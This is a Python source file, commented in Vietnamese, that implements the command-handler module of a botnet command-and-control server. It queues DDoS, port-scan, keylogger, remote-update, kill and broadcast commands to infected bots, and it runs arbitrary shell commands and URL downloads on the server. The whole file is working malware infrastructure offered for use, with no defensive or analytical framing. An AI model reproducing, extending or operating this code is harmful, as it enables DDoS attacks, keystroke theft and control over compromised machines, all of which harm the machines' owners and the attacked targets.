#!/usr/bin/env python3
"""
Command Handlers
Xử lý các lệnh từ bot
"""

import json
import subprocess
import os
from typing import Dict, Any, Optional
from pathlib import Path

class CommandHandler:
    """Xử lý lệnh từ bot"""
    
    def __init__(self, database, crypto):
        self.db = database
        self.crypto = crypto
    
    def execute_command(self, bot_id: str, command: str, params: Dict) -> Dict:
        """Thực thi lệnh trên server"""
        
        handlers = {
            'ping': self._handle_ping,
            'info': self._handle_info,
            'exec': self._handle_exec,
            'download': self._handle_download,
            'upload': self._handle_upload,
            'ddos': self._handle_ddos,
            'stop': self._handle_stop,
            'scan': self._handle_scan,
            'keylog': self._handle_keylog,
            'update': self._handle_update,
            'kill': self._handle_kill,
            'sleep': self._handle_sleep,
            'broadcast': self._handle_broadcast
        }
        
        handler = handlers.get(command)
        if handler:
            return handler(bot_id, params)
        else:
            return {'error': f'Unknown command: {command}'}
    
    def _handle_ping(self, bot_id: str, params: Dict) -> Dict:
        """Xử lý lệnh ping"""
        return {'status': 'pong', 'timestamp': time.time()}
    
    def _handle_info(self, bot_id: str, params: Dict) -> Dict:
        """Xử lý lệnh info"""
        bot = self.db.get_bot(bot_id)
        if bot:
            return {'info': bot}
        return {'error': 'Bot not found'}
    
    def _handle_exec(self, bot_id: str, params: Dict) -> Dict:
        """Xử lý lệnh exec trên server"""
        cmd = params.get('cmd', '')
        if not cmd:
            return {'error': 'No command specified'}
        
        try:
            result = subprocess.run(
                cmd, shell=True,
                capture_output=True, text=True,
                timeout=30
            )
            return {
                'stdout': result.stdout,
                'stderr': result.stderr,
                'returncode': result.returncode
            }
        except subprocess.TimeoutExpired:
            return {'error': 'Command timeout'}
        except Exception as e:
            return {'error': str(e)}
    
    def _handle_download(self, bot_id: str, params: Dict) -> Dict:
        """Xử lý lệnh download"""
        url = params.get('url', '')
        path = params.get('path', '')
        
        if not url:
            return {'error': 'No URL specified'}
        
        try:
            import requests
            response = requests.get(url, stream=True, timeout=30)
            response.raise_for_status()
            
            if not path:
                path = url.split('/')[-1] or 'downloaded_file'
            
            path = Path(path)
            path.parent.mkdir(parents=True, exist_ok=True)
            
            with open(path, 'wb') as f:
                for chunk in response.iter_content(chunk_size=8192):
                    f.write(chunk)
            
            return {
                'success': True,
                'path': str(path),
                'size': path.stat().st_size
            }
            
        except Exception as e:
            return {'error': str(e)}
    
    def _handle_upload(self, bot_id: str, params: Dict) -> Dict:
        """Xử lý lệnh upload"""
        return {'message': 'Upload not implemented in server'}
    
    def _handle_ddos(self, bot_id: str, params: Dict) -> Dict:
        """Xử lý lệnh ddos"""
        target = params.get('target', '')
        port = params.get('port', 80)
        duration = params.get('duration', 30)
        
        if not target:
            return {'error': 'No target specified'}
        
        # Send DDoS command to bot
        self.db.add_command(bot_id, 'ddos', {
            'target': target,
            'port': port,
            'duration': duration
        })
        
        return {
            'status': 'sent',
            'target': target,
            'port': port,
            'duration': duration
        }
    
    def _handle_stop(self, bot_id: str, params: Dict) -> Dict:
        """Xử lý lệnh stop"""
        self.db.add_command(bot_id, 'stop', {})
        return {'status': 'stop_command_sent'}
    
    def _handle_scan(self, bot_id: str, params: Dict) -> Dict:
        """Xử lý lệnh scan"""
        target = params.get('target', '')
        ports = params.get('ports', [])
        
        if not target:
            return {'error': 'No target specified'}
        
        self.db.add_command(bot_id, 'scan', {
            'target': target,
            'ports': ports
        })
        
        return {
            'status': 'sent',
            'target': target,
            'ports': ports
        }
    
    def _handle_keylog(self, bot_id: str, params: Dict) -> Dict:
        """Xử lý lệnh keylog"""
        action = params.get('action', 'start')
        self.db.add_command(bot_id, 'keylog', {'action': action})
        return {'status': f'keylog_{action}_sent'}
    
    def _handle_update(self, bot_id: str, params: Dict) -> Dict:
        """Xử lý lệnh update"""
        url = params.get('url', '')
        if not url:
            return {'error': 'No update URL specified'}
        
        self.db.add_command(bot_id, 'update', {'url': url})
        return {'status': 'update_sent'}
    
    def _handle_kill(self, bot_id: str, params: Dict) -> Dict:
        """Xử lý lệnh kill"""
        self.db.add_command(bot_id, 'kill', {})
        self.db.update_bot_status(bot_id, 'killed')
        return {'status': 'kill_sent'}
    
    def _handle_sleep(self, bot_id: str, params: Dict) -> Dict:
        """Xử lý lệnh sleep"""
        duration = params.get('duration', 60)
        self.db.add_command(bot_id, 'sleep', {'duration': duration})
        return {'status': 'sleep_sent', 'duration': duration}
    
    def _handle_broadcast(self, bot_id: str, params: Dict) -> Dict:
        """Xử lý lệnh broadcast đến tất cả bots"""
        command = params.get('command', '')
        broadcast_params = params.get('params', {})
        
        if not command:
            return {'error': 'No command to broadcast'}
        
        # Get all active bots
        bots = self.db.get_all_bots('active')
        
        # Send command to all bots
        count = 0
        for bot in bots:
            bot_id = bot['id']
            self.db.add_command(bot_id, command, broadcast_params)
            count += 1
        
        return {
            'status': 'broadcast_sent',
            'bots_count': count,
            'command': command
        }

import time